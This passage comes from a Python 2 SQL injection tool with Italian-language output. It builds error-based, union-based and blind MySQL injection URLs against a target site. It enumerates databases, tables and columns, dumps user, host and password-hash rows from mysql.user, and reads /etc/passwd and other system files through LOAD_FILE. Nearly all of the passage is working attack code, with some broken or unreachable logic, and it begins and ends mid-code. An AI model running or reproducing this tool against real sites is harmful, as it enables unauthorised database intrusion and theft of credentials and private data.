          print "[-] Potrebbe NON essere necessaria la metodologia Blind, in caso contrario deve esserci un errore nell'url o l'injection non e possibile [-]";file.write("\n[-] Potrebbe NON essere necessaria la metodologia Blind, in caso contrario deve esserci un errore nell'url o l'injection non e possibile [-]")
          print "\n[!] !!! ATTENZIONE !!! Se in seguito la pagina non resultera exploitabile riprovate il --test-blind stavolta con il comando --string-blind=STRINGA , e inserisci la query manualmente per far risultare necessaria la metologia Blind [!]\n\n\n"
          blind_sess = no
          mt_bl = off

####################################################
## TIPOLOGIA TEST METODO ERROR BASED MYSQLINJECTION
####################################################

if mode == "--test-error" or mode == "--test-all" or mode == "--force-test" or mode == "None":
   print "\n============================================-"
   print "==|   TEST SQL INJECTION - ERROR BASED   |=="
   print "============================================-" 
   print "[1] Test MySQL OR Error Based (WHERE o HAVING clausola)....";file.write("\n[+] Test Error Based (Basic Query....")
   head_url = url
   inj = ")"+arg_eva+"AND"+arg_eva+"(SELECT"+arg_eva+"7293"+arg_eva+"FROM(SELECT"+arg_eva+"COUNT(*),CONCAT(0x1e,0x1e,(SELECT"+arg_eva+"MID((IFNULL(CAST(0x1e,0x1e,@@datadir,0x1e,0x1e"+arg_eva+"AS"+arg_eva+"CHAR),0x20)),1,54)"+arg_eva+"FROM"+arg_eva+"INFORMATION_SCHEMA.SCHEMATA"+"LIMIT"+arg_eva+"1,1),0x1e,0x1e,FLOOR(RAND(0)*2))x"+arg_eva+"FROM"+arg_eva+"INFORMATION_SCHEMA.CHARACTER_SETS"+arg_eva+"GROUP"+arg_eva+"BY"+arg_eva+"x)a)--"+arg_eva+"QrgI"
   source = inviodati(head_url,inj)
   match = re.findall("\x1e\x1e\S+",source)
   if len(match) >= 1: 
      match = match[0][0:].split("\x1e")
      testx = match[2]
      if testx != "":  
         print "[+] Basic Query Error Based Funzionante" 
         print "text:", text
         print "[+] Il Parametro risulta vulnerabile al metodo Error-Based (Basic Query)" 
         debugurl = site+arg_eva+"AND"+arg_eva+"SELECT"+arg_eva+"(CONCAT"+arg_eva+"(QUERY)"+arg_eva+"AND"+arg_eva+"1=2"
         print "\n\n[!] SQLi URL Debug:",debugurl;file.write("\n\n[!] SQLi URL: "+debugurl)
         print "------------------------"
         mihturl = site+arg_eva+"AND"+arg_eva+"SELECT"+arg_eva+"(CONCAT"+arg_eva+"("+"MIHT"+")"+arg_eva+"AND"+arg_eva+"1=2"
         print "[!] MIHT INJ URL:",mihturl;file.write("\n[!] PRO_INJECTOR URL: "+mihturl)
         print "\n[#] Richieste URL Inviate: ",gets;file.write("\n[#] Richieste URL Inviate: "+str(gets))
         print "\n------------------------"
         print "[-] Chiusura: %s" % time.strftime("%X");file.write("\n[#] %s" % time.strftime("%X"))
         print "------------------------"
      else:
         print "[-] Basic Query Error Based Non Funzionante" 
         print "text:", text
         print "[-] Il Parametro non risulta vulnerabile al metodo Error-Based (Basic Query)\n------------\n"

####################################################           
## TIPOLOGIA TEST METODO UNION BASED MYSQLINJECTION
####################################################
if mode == "--test-union" or mode == "--test-all":

        print "[+] Test per definire il numero di Colonne ....";file.write("\n[+] Test per definire il numero di Colonne....")
        print "[1] Test MySQL ORDER BY Error Based ....";file.write("\n[+][1] Test MySQL ORDER BY Error Based ....")
        connection = httplib.HTTPConnection(url)
        azurl = connection.getresponse()
        for x in xrange(1,colmax):
         try:
          sys.stdout.write("%s," % (x))
          file.write(str(x)+",")
          sys.stdout.flush()
          ORDER = str(x)
          inj = arg_eva+"ORDER"+arg_eva+"BY"+ORDER+arg_end
          source = inviodati(head_url,inj)
          for y in checkfor:
             collFound = re.findall(y,source)
             if len(collFound) != 0:
               nulFound.append(collFound[0])
               if len(nulFound) >= 1:
                 print "diocane:",len(checkfor)
                 sys.exit(1)

         except (KeyboardInterrupt, SystemExit):
                        raise
         except:
                        pass
                        
        print "\n[-] Non e possibile definire il numero delle colonne."
        file.write("\n[!] Scusa, Non e possibile definire il numero delle colonne.")
        print "[-] Il Target non e vulnerabile al metodo MySQL Union-Based. "
        print "[-] Assicurarsi che il target disponga di un database MySQL4+."
        print "[-] Oppure Provare a cambiare variabile colmax o provare unaltra tipologia di injection."
        print "\n------------------------"
        print "[#] Chiusura: %s" % time.strftime("%X");file.write("\n[+] %s" % time.strftime("%X"))
        print "------------------------"
        print "[#] TEST MYSQL INJECTION UNION BASED coded by IceBergX"
        print "[#] Uscita..\n"
        sys.exit(1)

elif mode == "--tesdd-union" or mode == "--tesdt-all":
        print "[+] Test in corso: ",
        file.write("\n[+] Test in corso: ",)
        checkfor=[];nullFound=[];nullnum=[];icebergx = ""
        sitenew = mdurl+"+UNION+ALL+SELECT+"
        for x in xrange(1,colmax):
                try:
                        sys.stdout.write("%s," % (x))
                        file.write(str(x)+",")
                        sys.stdout.flush()
                        MITH = "ice"+str(x)+"berg"
                        checkfor.append(MITH)  
                        if x > 1: 
                                sitenew += ","
                        sitenew += "0x"+MITH.encode("hex")	
                        finalurl = sitenew+arg_end
                        source = GetThatShit(finalurl)
                        for y in checkfor:
                                colFound = re.findall(y,source)
                                if len(colFound) != 0:
                                        nullFound.append(colFound[0])
                        if len(nullFound) >= 1:
                                print "\n[+] Numero di colonne totali:",len(checkfor);file.write("\n[+] Numero delle Colonne: "+str(len(checkfor)))
                                print "[+] Colonne Vulnerabili: ",;file.write("\n[+] Numero delle Colonne non definibile #: ",)
                                for z in nullFound:
                                        nullcol = re.findall(("\d+"),z)
                                        nullnum.append(nullcol[0])
                                        sys.stdout.write("%s," % (nullcol[0]))
                                        file.write(str(nullcol[0])+",")
                                        sys.stdout.flush()
                                for z in xrange(0,len(checkfor)):
                                        z+=1
                                        if z > 1:
                                                icebergx += ","
                                        icebergx += str(z)
                                site = site+arg_eva+"AND"+arg_eva+"1=2"+arg_eva+"UNION"+arg_eva+"SELECT"+arg_eva+icebergx+arg_end
                                print "\n\n[!] SQLi URL Debug:",site;file.write("\n\n[!] SQLi URL: "+site)
                                for z in nullnum:
                                        site = site.replace("+"+z+",","+MITH,")
                                        site = site.replace(","+z+",",",MITH,")
                                        site = site.replace(","+z+arg_end,",MITH"+arg_end)
                                print "------------------------"
                                print "[!] MIHT INJ URL:",site;file.write("\n[!] PRO_INJECTOR URL: "+site)
                                print "\n[#] Richieste URL Inviate: ",gets;file.write("\n[#] Richieste URL Inviate: "+str(gets))
                                print "\n------------------------"
                                print "[#] Chiusura: %s" % time.strftime("%X");file.write("\n[#] %s" % time.strftime("%X"))
                                print "------------------------"
                                
                                file.close();sys.exit(1)
                except (KeyboardInterrupt, SystemExit):
                        raise
                except:
                        pass
                        
        print "\n[-] Non e possibile definire il numero delle colonne."
        file.write("\n[!] Scusa, Non e possibile definire il numero delle colonne.")
        print "[-] Il Target non e vulnerabile al metodo MySQL Union-Based. "
        print "[-] Assicurarsi che il target disponga di un database MySQL4+."
        print "[-] Oppure Provare a cambiare variabile colmax o provare unaltra tipologia di injection."
        print "\n------------------------"
        print "[#] Chiusura: %s" % time.strftime("%X");file.write("\n[+] %s" % time.strftime("%X"))
        print "------------------------"
        print "[#] TEST MYSQL INJECTION UNION BASED coded by IceBergX"
        print "[#] Uscita..\n"
        sys.exit(1)

####################################################
## COMANDO --boolean , TEST BOOLEAN BADE INJECTION
####################################################
if mode == "--boolean":
        print "\n\n\n\t\t[!] TEST BOOLEAN BASED INJECTION [!]\n\n" 
        sys.exit(1)

####################################################
## COMANDO --time , TEST TIME BASED MySQL INJECTION
####################################################
if mode == "--time":
        print "\n\n\n\t\t[!] TEST TIME BASED INJECTION [!]\n\n" 
        sys.exit(1)


####################################################
## COMANDO --info , SQL INJECTION MySQL Information
####################################################
if mode == "--info":
  if url[:4] != "http": 
    url = "http://"+url
  head_url = url
  print "\n--------------------------------------------"
  print "--|  MySQL Informations Database/Server  |--"
  print "--------------------------------------------" 
  if blind_sess == "yes" and mt_bl == "on":
    inj = inj.replace("MIHT","0x1e,0x1e,version(),0x1e,database(),0x1e,@@hostname,0x1e,@@VERSION_COMPILE_OS,0x1e,@@VERSION_COMPILE_MACHINE,0x1e,0x1e)")
  elif blind_sess == "no" and mt_bl == "off":
        inj = inj.replace("MIHT","0x1e,0x1e,version(),0x1e,@@database,0x1e,@@hostname,0x1e,@@VERSION_COMPILE_OS,0x1e,@@VERSION_COMPILE_MACHINE,0x1e,0x1e)")
  print "\n\n[*] Configurazione del server e dbms MySQL...\n";file.write("\n\n[+] Raccolta di Configurazione del server e dbms MySQL...\n")
  source = inviodati(head_url,inj)
  match = re.findall("\x1e\x1e\S+",source)
  if len(match) >= 1: 
    match = match[0][0:].split("\x1e")
    version = match[2]
    database = match[3]
    hostname = match[4]
    systemos = match[5]
    systemachine= match[6]
    if version != "" and database != "" and hostname != "" and systemos != "" and systemachine != "":
      print "-------------------------------------"
      print "[+] Database:", database;file.write("\t[+] Database: "+database+"\n")
      print "[+] Versione:", version;file.write("\t[+] Version: "+version)
      print "[+] Hostname:", hostname;file.write("\t[+] Hostname: "+hostname)
      print "[+] SystemOS:", systemos;file.write("\t[+] SystemOS: "+systemos)
      print "[+] Powered-By:", systemachine;file.write("\t[+] Powered-By: "+systemachine+"\n")
      print "-------------------------------------\n\n"
    else:   
      inj = inj.replace("MIHT","0x1e,0x1e,database(),0x1e,0x1e")
      source = inviodati(head_url,inj)
      match = re.findall("\x1e\x1e\S+",source)
      if len(match) >= 1: 
        match = match[0][0:].split("\x1e")
        d_database = match[2]
        print "-------------------------------------"
        print "[+] Database:", d_database;file.write("\t[+] Database: "+d_database+"\n")
        print "-------------------------------------"
      else:
                           print "\n[-] Sembra ci sia un problema con l'URL. Si Prega di Verificare e Riprovare.\n[*] URL DEBUG:",head_url+inj.replace("+",arg_eva),"\n"

                           inj = inj.replace("MIHT","0x1e,0x1e,version(),0x1e,0x1e")
                           source = inviodati(head_url,inj)
                           match = re.findall("\x1e\x1e\S+",source)
                           if len(match) >= 1: 
                              match = match[0][0:].split("\x1e")
                              d_version = match[2]
                              print "-------------------------------------"
                              print "[+] Versione:", database;file.write("\t[+] Versione: "+d_version+"\n")
                              print "-------------------------------------"
                           else:
                              print "\n[-] Sembra ci sia un problema con l'URL. Si Prega di Verificare e Riprovare.\n[*] URL DEBUG:",head_url+inj.replace("+",arg_eva),"\n"

                           head_URL = url.replace("MIHT","0x1e,0x1e,@@hostname,0x1e,0x1e")
                           source = GetThatShit(head_URL)
                           match = re.findall("\x1e\x1e\S+",source)
                           if len(match) >= 1: 
                              match = match[0][0:].split("\x1e")
                              d_hostname = match[2]
                              print "-------------------------------------"
                              print "[+] Hostname:", d_hostname;file.write("\t[+] Hostname: "+d_hostname+"\n")
                              print "-------------------------------------"
                           else:
                              print "\n[-] Sembra ci sia un problema con l'URL. Si Prega di Verificare e Riprovare.\n[DEBUG]:",head_URL.replace("+",arg_eva),"\n"

                           head_URL = url.replace("MIHT","0x1e,0x1e,@@VERSION_COMPILE_OS),0x1e,0x1e")
                           source = GetThatShit(head_URL)
                           match = re.findall("\x1e\x1e\S+",source)
                           if len(match) >= 1: 
                              match = match[0][0:].split("\x1e")
                              d_systemos = match[2]
                              print "-------------------------------------"
                              print "[+] SystemOS:", d_systemos;file.write("\t[+] SystemOS: "+d_systemos+"\n")
                              print "-------------------------------------"
                           else:
                              print "\n[-] Sembra ci sia un problema con l'URL. Si Prega di Verificare e Riprovare.\n[DEBUG]:",head_URL.replace("+",arg_eva),"\n"

                           head_URL = url.replace("MIHT","0x1e,0x1e,@@VERSION_COMPILE_MACHINE,0x1e,0x1e")
                           source = GetThatShit(head_URL)
                           match = re.findall("\x1e\x1e\S+",source)
                           if len(match) >= 1: 
                              match = match[0][0:].split("\x1e")
                              d_systemachine = match[2]
                              print "-------------------------------------"
                              print "[+] Powered-By:", d_systemachine;file.write("\t[+] Powered-By: "+d_systemachine+"\n")
                              print "-------------------------------------"
                           else:
                              print "\n[-] Sembra ci sia un problema con l'URL. Si Prega di Verificare e Riprovare.\n[DEBUG]:",head_URL.replace("+",arg_eva),"\n"
                              sys.exit(1)
                    
  else:     
        print "[*] Iniezzione ed Estrazione CON Metodo Blind, uso limitato a Boolean, Time Based e Stacked Queries [*]"
        if midurlb == "" or midurlt == "" or midurls == "":
              print "[!] Non Puoi eseguire iniezzioni ed estrazioni di query se prima non esegui nessun test [!]"
              print "[!] Se non hai effettuato nessun test prova --test-all o un test specifico [!]"
              print "[!] Se il parametro non risulta iniettabile allora prova riprova con un altra pagina [!]"
              sys.exit(1)
              if midurl[:4] != "http": 
                 midurl = "http://"+midurl
              print "\n--------------------------------------------"
              print "--|  MySQL Informations Database/Server  |--"
              print "--------------------------------------------"
              print "[+] BLIND METHOD Esecuzione della ricerca della versione di MySQL...";file.write("\n[+] Esecuzione della ricerca della versione di MySQL...")
              while 1:
                              config_URL = url+"+and+substring(@@version,1,1)="+str(ser_ver)
                              source = GetThatShit(config_URL)
                              match = re.findall(arg_string,source)
                              if len(match) >= 1:
                                      print "\t[+] MySQL >= v"+str(ser_ver)+".0.0 Trovata!";file.write("\n\t[+] MySQL >= v"+str(ser_ver)+".0.0 Trovata!")
                                      version += str(ser_ver)
                                      break
                                      if ser_ver == 6:
                                              print "[-] Non e possibile determinare la versione di MySQL.\n[-] Done"
                                              ser_ver+=1

if mode == "--roles" or mode == "--info":
        head_URL = url.replace("MIHT","0x"+"MIHT".encode("hex"))+"mysql.user"+arg_end
        head_URL = url.replace("MIHT","0x"+"MIHT".encode("hex"))+"INFORMATION_SCHEMA.USER_PRIVILEGES"+arg_end
        source = GetThatShit(head_URL)
        match = re.findall("MITH",source)
        if len(match) >= 1:
                yesno = "SI"
        else:
                yesno = "NO"
        print "[*] Configurazione Privilegi e Users di MySQL.... [*]"
        print "[+] Accesso a MySQL Database:",yesno;file.write("\n\n[+] Accesso a MySQL Database: "+str(yesno))
        if yesno == "YES":
                print "[*] Estrazione MySQL Privileges [*]";file.write("\n\n[*] Estrazione MySQL Privileges [*]")
                head_URL = midurl.replace("MITH","concat(0x1e,0x1e,COUNT(*),0x1e,0x20)")+"+FROM+mysql.user"+arg_end
                source = GetThatShit(head_URL)
                match = re.findall("\x1e\x1e\S+",source);match = match[0].strip("\x1e").split("\x1e");userend = match[0]
                print "[!] Numero degli utenti in mysql.user :",userend;file.write("[!] Numero degli utenti in mysql.user :: "+str(userend))

                headURL = midurl.replace("MITH","0x1e,0x1e,grantee,0x1e,0x20)")
                head_URL = head_URL+"+FROM+information_schema.user_privileges+LIMIT+NUM,1"+arg_end
                source = GetThatShit(head_URL)
                match = re.findall("\x1e\x1e\S+",source);match = match[0].strip("\x1e").split("\x1e");userend = match[0]
                print "[+] Utente Grantee:",userend;file.write("[+] Utente Grantee: "+str(userend))

                head_URL = midurl.replace("MITH","0x1e,0x1e,privilege_type,0x1e,0x20)")
                head_URL = head_URL+"+FROM+information_schema.user_privileges+LIMIT+NUM,1"+arg_end
                source = GetThatShit(head_URL)
                match = re.findall("\x1e\x1e\S+",source);match = match[0].strip("\x1e").split("\x1e");userend = match[0]
                print "[!] Numero degli utenti in mysql.user :",userend;file.write("[!] Numero degli utenti in mysql.user :: "+str(userend))

                head_URL = midurl.replace("MITH","0x1e,0x1e,is_grantable,0x1e,0x20)")
                head_URL = head_URL+"+FROM+information_schema.user_privileges+LIMIT+NUM,1"+arg_end
                source = GetThatShit(head_URL)
                match = re.findall("\x1e\x1e\S+",source);match = match[0].strip("\x1e").split("\x1e");userend = match[0]
                print "[!] Numero degli utenti in mysql.user :",userend;file.write("[!] Numero degli utenti in mysql.user :: "+str(userend))
                head_URL = midurl.replace("MITH","concat(0x1e,0x1e,host,0x1e,user,0x1e,password,0x1e,0x20)")
                head_URL = head_URL+"+FROM+mysql.user+LIMIT+0,1"+arg_end
                for x in range(0,int(userend)):
                        try: 
                                source = GetThatShit(head_URL.replace("NUM",str(x)))
                                match = re.findall("\x1e\x1e\S+",source)
                                match = match[0].strip("\x1e").split("\x1e")
                                if len(match) != 3:
                                        nullvar = "NULL"
                                        match += nullvar
                                print "\t["+str(x)+"]",match[0]+":"+match[1]+":"+match[2];file.write("\n["+str(x)+"] "+str(match[0])+":"+str(match[1])+":"+str(match[2]))
                        except (KeyboardInterrupt, SystemExit):
                                raise
                        except:
                                pass
        else:
                print "\n[-] Visualizzazione di MySQL user e fallita!\n[-] Non e possibile accedere al MySQL Database in questo target!"
                file.write("\n\n[-] La Visualizzazione di MySQL user e fallita!\n[-] Non e possibile accedere al MySQL Database in questo target!")
        head_URL = site.replace("MITH","concat(load_file(0x2f6574632f706173737764),0x3a,0x494345)")+arg_end
        source = GetThatShit(head_URL)
        match = re.findall("MITH",source)
        if len(match) >= 1:
                yesno = "SI"
        else:
                yesno = "NO"
        print "\n[+] Utilizzo di Load_File:",yesno;file.write("\n\n[+] Utilizzo di Load_File: "+str(yesno))
        if yesno == "SI":
                fuzz_load = open(loadfilefuzz, "r").readlines()
                head_URL = site.replace("MITH","concat(load_file('%2Fetc%2Fpasswd'),0x3a,0x494345)")+arg_end
                source = GetThatShit(head_URL)
                match = re.findall("MITH",source)
                if len(match) > 1:
                        onoff = "OFF"
                else:
                        onoff = "ON"		
                print "\n[+] Magic quotes are:",onoff
                yesno = str(raw_input("\n[!] Would You like to fuzz LOAD_FILE (Yes/No): "))
                if yesno == "Y" or yesno == "y" or yesno == "Yes" or yesno == "yes":
                        print "\n[+] Starting Load_File Fuzzer...";file.write("\n\n[+] Starting Load_File Fuzzer...")
                        print "[+] Numero di file di sistema trovati:",len(fuzz_load),"\n";file.write("\n[+] Numero di file di sistema trovati: "+str(len(fuzz_load))+"\n")
                        for sysfile in fuzz_load:
                                sysfile = sysfile.rstrip("\n")
                                if proxy != "None":
                                        sysfile = sysfile.replace("/","%2F")
                                        sysfile = sysfile.replace(".","%2E")
                                if onoff == "OFF":
                                        head_URL = site.replace("MITH","concat(LOAD_FILE(\'"+sysfile+"\'),0x3a,0x494345)")+arg_end
                                else:
                                        head_URL = site.replace("MITH","concat(LOAD_FILE(0x"+sysfile.encode("hex")+"),0x494345)")+arg_end
                                source = GetThatShit(head_URL)
                                match = re.findall("MITH",source)
                                if len(match) > 0:
                                    print "[!] Trovato",sysfile;file.write("\n[!] Trovato "+sysfile)
                                    head_URL = head_URL.replace("concat(","")
                                    head_URL = head_URL.replace(",0x3a,0x494345)","")
                                    print "[!]",head_URL;file.write("\n[!] "+head_URL)
        else:
                print "\n[-] Load_File Fuzzer non ha avuto successo!\n[-] Non e possibile utilizzare Load_File in questo target!"
                file.write("\n\n[-] Load_File Fuzzer non ha avuto successo!\n[-] Non e possibile utilizzare Load_File in questo target!")        
                

if mode == "--schema" or mode == "--dbs" or mode == "--full":
        if version[0] == str(4):
                print "\n[-] La modalita selezionata non e compatibile con MySQL v4 Servers"
                print "[-] -h per le opzioni"
                sys.exit(1)

if mode == "--fuzz":
        fuzz_tables = open(tablefuzz, "r").readlines()
        fuzz_columns = open(columnfuzz, "r").readlines()
        print "[+] Avvio ricerca Tabelle e Colonne...";file.write("[+] Avvio ricerca Tabelle e Colonne...")
        print "[+] Numero di Tabelle che sono state trovate:",len(fuzz_tables);file.write("\n[+] Numero di Tabelle che sono state trovate: "+str(len(fuzz_tables)))
        print "[+] Numero di colonne che sono state trovate:",len(fuzz_columns);file.write("\n[+] Numero di colonne che sono state trovte: "+str(len(fuzz_columns)))
        print "[+] Ricerca di tavole e colonne...";file.write("\n[+] Ricerca di tavole e colonne...")
        if arg_blind == "--blind":
                fuzz_URL = site+"+and+(SELECT+1+from+TABLE+limit+0,1)=1"
        else:
                fuzz_URL = site.replace("MITH","0x"+"MITH".encode("hex"))+"+FROM+TABLE"+arg_end
        for table in fuzz_tables:
                table = table.rstrip("\n")
                table_URL = fuzz_URL.replace("TABLE",table)
                source = GetThatShit(table_URL)
                if arg_blind == "--blind":
                        match = re.findall(arg_string,source)
                else:
                        match = re.findall("MITH", source);
                if len(match) > 0:
                        print "\n[!] Nome della Tabella Trovata:",table;file.write("\n\n[+] Nome della Tabella Trovata: "+str(table))
                        print "\n[+] Ora stiamo cercando le colonne all'interno della \""+table+"\"";file.write("\n\n[+] Ora stiamo cercando le colonne all'interno della \""+str(table)+"\"")
                        if arg_blind == "--blind":
                                table_URL = site+"+and+(SELECT+substring(concat(1,COLUMN),1,1)+from+"+table+"+limit+0,1)=1"
                        for column in fuzz_columns:
                                column = column.rstrip("\n")
                                if arg_blind == "--blind":
                                        column_URL = table_URL.replace("COLUMN",column)
                                else:
                                        column_URL = table_URL.replace("0x494345","concat(0x494345,0x3a,"+column+")")
                                source = GetThatShit(column_URL)
                                if arg_blind == "--blind":
                                        match = re.findall(arg_string,source)     
                                else:
                                        match = re.findall("MITH",source)
                                if len(match) > 0:
                                        print "[!] Nome della Colonna trovata:",column;file.write("\n[!] Nome della Colonna trovata:"+column)	
                        print "[-] Ricerco delle colonne all'interno della tavola\""+table+"\" Completata!";file.write("\n[-] Ricerco delle colonne all'interno della tavola \""+str(table)+"\" Completata!!")

if mode == "--schema":
    
    if arg_database != "None" and arg_table == "None":
            
        if arg_blind == "--blind":
                
            print "[+] Visualizzazione delle tabelle dal Database \""+arg_database+"\"";file.write("\n[+] Visualizzazione delle tabelle all'interno del Database \""+arg_database+"\"")
            count_URL = site+"+and+((SELECT+COUNT(table_name)"
            count_URL += "+FROM+information_schema.TABLES+WHERE+table_schema=0x"+arg_database.encode("hex")+"))"
            line_URL = site+"+and+ascii(substring((SELECT+table_name"
            line_URL += "+FROM+information_schema.TABLES+WHERE+table_schema=0x"+arg_database.encode("hex")
        else:
            print "[+] Visualizzazione delle Tabelle e Colonne dal Database \""+arg_database+"\""
            file.write("\n[+] Visualizzazione delle Tabelle e Colonne dal Database \""+arg_database+"\"")
            line_URL = site.replace("MITH","concat(0x1e,0x1e,table_schema,0x1e,table_name,0x1e,column_name,0x1e,0x20)")
            line_URL += "+FROM+information_schema.columns+WHERE+table_schema=0x"+arg_database.encode("hex")
            count_URL = site.replace("MITH","concat(0x1e,0x1e,COUNT(table_schema),0x1e,0x20)")
            count_URL += "+FROM+information_schema.tables+WHERE+table_schema=0x"+arg_database.encode("hex")
            arg_row = "Tables"
        if arg_database != "None" and arg_table != "None":
            
            if arg_blind == "--blind":
                print "[+] Visualizzazione delle colonne dal \""+arg_database+"\" e dalla tabella \""+arg_table+"\""
                file.write("\n[+] Visualizzazione delle colonne dal \""+arg_database+"\" e dalla tabella \""+arg_table+"\"")
                count_URL = site+"+and+((SELECT+COUNT(column_name)"
                count_URL += "+FROM+information_schema.COLUMNS+WHERE+table_schema=0x"+arg_database.encode("hex")+"+AND+table_name+=+0x"+arg_table.encode("hex")+"))"
                line_URL = site+"+and+ascii(substring((SELECT+column_name"
                line_URL += "+FROM+information_schema.COLUMNS+WHERE+table_schema=0x"+arg_database.encode("hex")+"+AND+table_name+=+0x"+arg_table.encode("hex")
            else:
                print "[+] Visualizzazione delle colonne dal \""+arg_database+"\" e dalla tabella \""+arg_table+"\""
                file.write("\n[+] Visualizzazione delle colonne dal \""+arg_database+"\" e dalla tabella \""+arg_table+"\"")
                line_URL = site.replace("MITH","concat(0x1e,0x1e,table_schema,0x1e,table_name,0x1e,column_name,0x1e,0x20)")
                line_URL += "+FROM+information_schema.COLUMNS+WHERE+table_schema=0x"+arg_database.encode("hex")+"+AND+table_name+=+0x"+arg_table.encode("hex")
                count_URL = site.replace("MITH","concat(0x1e,0x1e,COUNT(*),0x1e,0x20)")
                count_URL += "+FROM+information_schema.COLUMNS+WHERE+table_schema=0x"+arg_database.encode("hex")+"+AND+table_name+=+0x"+arg_table.encode("hex")



	    arg_row = "Columns"

elif mode == "--dump":                
	print "[+] Visualizzazione Dati dal database \""+str(arg_database)+"\" Tabella \""+str(arg_table)+"\""
	file.write("\n[+] Visualizzazione Dati dal databas \""+str(arg_database)+"\" Tabella \""+str(arg_table)+"\"")
        print "[+] Colonne(s) "+str(arg_columns);file.write("\n[+] Colonne(s) "+str(arg_columns))
        if arg_blind == "--blind":
                MITH = ""
                for column in arg_columns:
                        MITH += column+",0x3a,"
                MITH = MITH.rstrip("0x3a,")
                count_URL = site+"+and+((SELECT+COUNT(*)+FROM+"+arg_database+"."+arg_table
                line_URL = site+"+and+ascii(substring((SELECT+concat("+MITH+")+FROM+"+arg_database+"."+arg_table
        else:
                for column in arg_columns:
                        MITH += column+",0x1e,"
                count_URL = site.replace("MITH","concat(0x1e,0x1e,COUNT(*),0x1e,0x20)")+"+FROM+"+arg_database+"."+arg_table
                line_URL = site.replace("MITH",MITH+"0x1e,0x20)")+"+FROM+"+arg_database+"."+arg_table
        if arg_where != "" or arg_orderby != "":
                if arg_where != "":
                        arg_where = arg_where.split(",")
                        print "[+] WHERE clause:","\""+arg_where[0]+"="+arg_where[1]+"\""
                        arg_where = "WHERE+"+arg_where[0]+"="+"0x"+arg_where[1].encode("hex")
                if arg_orderby != "":
                        arg_orderby = "ORDER+BY+'"+arg_orderby+"'"
                        print "[+] ORDERBY clause:",arg_orderby
                count_URL += "+"+arg_where
                line_URL += "+"+arg_where+"+"+arg_orderby
        if version[0] == 4:
                count_URL = site.replace("MITH","concat(0x1e,0x1e,COUNT(*),0x1e,0x20)")+"+FROM+"+arg_table
        	line_URL = site.replace("MITH",MITH+"0x1e,0x20)")+"+FROM+"+arg_table

elif mode == "--full":
	print "[+] Avvio di Full SQLi information_schema..."
	line_URL = site.replace("MITH","concat(0x1e,0x1e,table_schema,0x1e,table_name,0x1e,column_name,0x1e,0x20)")
	line_URL += "+FROM+information_schema.columns+WHERE+table_schema!=0x"+"information_schema".encode("hex")
        count_URL = site.replace("MITH","concat(0x1e,0x1e,COUNT(*),0x1e,0x20)")
        count_URL += "+FROM+information_schema.columns+WHERE+table_schema!=0x"+"information_schema".encode("hex")
		
elif mode == "--dbs":
	print "[+] Visualizzazione di tutti i Database dell'user corrente a cui hai accesso!"
	file.write("\n[+] Visualizzazione di tutti i Database dell'user corrente a cui hai accesso!")
        if arg_blind == "--blind":
                count_URL = site+"+and+((SELECT+COUNT(schema_name)"
                count_URL += "+FROM+information_schema.schemata+where+schema_name+!=+0x"+"information_schema".encode("hex")+"))"
                line_URL = site+"+and+ascii(substring((SELECT+schema_name"
                line_URL += "+from+information_schema.schemata+where+schema_name+!=+0x"+"information_schema".encode("hex")
        else:
                count_URL = site.replace("MITH","concat(0x1e,0x1e,COUNT(*),0x1e,0x20)")
                count_URL += "+FROM+information_schema.schemata+WHERE+schema_name!=0x"+"information_schema".encode("hex")
                line_URL = site.replace("MITH","concat(0x1e,0x1e,schema_name,0x1e,0x20)")
                line_URL += "+FROM+information_schema.schemata+WHERE+schema_name!=0x"+"information_schema".encode("hex")
	arg_row = "Databases"

if mode == "--test-blind":
        count_URL+="))"
        line_URL+="+LIMIT+"
else:
        count_URL += arg_end
        line_URL += "+LIMIT+NUM,1"+arg_end
        
if mode == "--info" and arg_blind == "--blind":
        head_URL = site+"+and+(SELECT+1+from+mysql.user+limit+0,1)=1"
        source = GetThatShit(head_URL)
        match = re.findall(arg_string,source)
        if len(match) >= 1:
                yesno = "SI <-- w00t w00t\n[!] Richio Info: --dump -D mysql -T user -C user,password"
        else:
                yesno = "NO"
        print "\n[+] Si puo accedere a MySQL Database:",yesno;file.write("\n\n[+] Si puo accedere a MySQL Database: "+str(yesno))
        print "\n[+] Visualizzazione della versione del database, username@location, e il nome del database!"
	file.write("\n\n[+] Visualizzazione della versione del database, username@location, e il nome del database!")
	line_URL = site+"+and+ascii(substring((SELECT+concat(version(),0x3a,user(),0x3a,database())),"
        row_value = 1

if mode == "--schema" or mode == "--dump" or mode == "--dbs" or mode == "--full":
        if arg_blind == "--blind":
                row_value = GuessValue(count_URL)
        else:
                source = GetThatShit(count_URL)
                match = re.findall("\x1e\x1e\S+",source)
                match = match[0][2:].split("\x1e")
                row_value = match[0]
        print "[+] Numero di "+arg_row+": "+str(row_value);file.write("\n[+] Numero di "+arg_row+": "+str(row_value)+"\n")

if mode != "--test-blind":
        if mode == "--schema" or mode == "--dump" or mode == "--dbs" or mode == "--full":
                while int(table_num) != int(row_value):
                        try:
                                source = GetThatShit(line_URL.replace("NUM",str(num)))
                                match = re.findall("\x1e\x1e\S+",source)
                                if len(match) >= 1:
                                        if mode == "--schema" or mode == "--full":
                                                match = match[0][2:].split("\x1e")
                                                if cur_db != match[0]:			
                                                        cur_db = match[0]
                                                        if table_num == 0:
                                                                print "\n[Database]: "+match[0];file.write("\n[Database]: "+match[0]+"\n")
                                                        else:
                                                                print "\n\n[Database]: "+match[0];file.write("\n\n[Database]: "+match[0]+"\n")
                                                        print "\n ---------------------\n [#] [Table] >>> \n --------------------- \n\t[Columns]";file.write("[Table: Columns]\n")
                                                if cur_table != match[1]:
                                                        print "\n ---------------------\n ["+str(table_num+1)+"] "+match[1]+" >>>\n ---------------------"+"\n\t"+match[2],
                                                        
                                                        file.write("\n ---------------------\n["+str(table_num+1)+"] "+match[1]+" >>>\n ---------------------"+"\n\t"+match[2])
                                                        
                                                        cur_table = match[1]
                                                        
                                                        table_num = int(table_num) + 1
                                                else:
                                                        sys.stdout.write("\n\t%s" % (match[2]))
                                                        file.write("\n\t"+match[2])
                                                        sys.stdout.flush()
                                        
                                        elif mode == "--dbs":                                        
                                                match = match[0]
                                                if table_num == 0:
                                                        print "\n["+str(num+1)+"]",match;file.write("\n["+str(num+1)+"]"+str(match))
                                                else:
                                                        print "["+str(num+1)+"]",match;file.write("\n["+str(num+1)+"]"+str(match))
                                                table_num+=1
                                        
                                        elif mode == "--dump":
                                                match = re.findall("\x1e\x1e+.+\x1e\x1e",source)
                                                if match == []:
                                                        match = ['']
                                                else:
                                                        match = match[0].strip("\x1e").split("\x1e")
                                                if arg_rowdisp == 1:
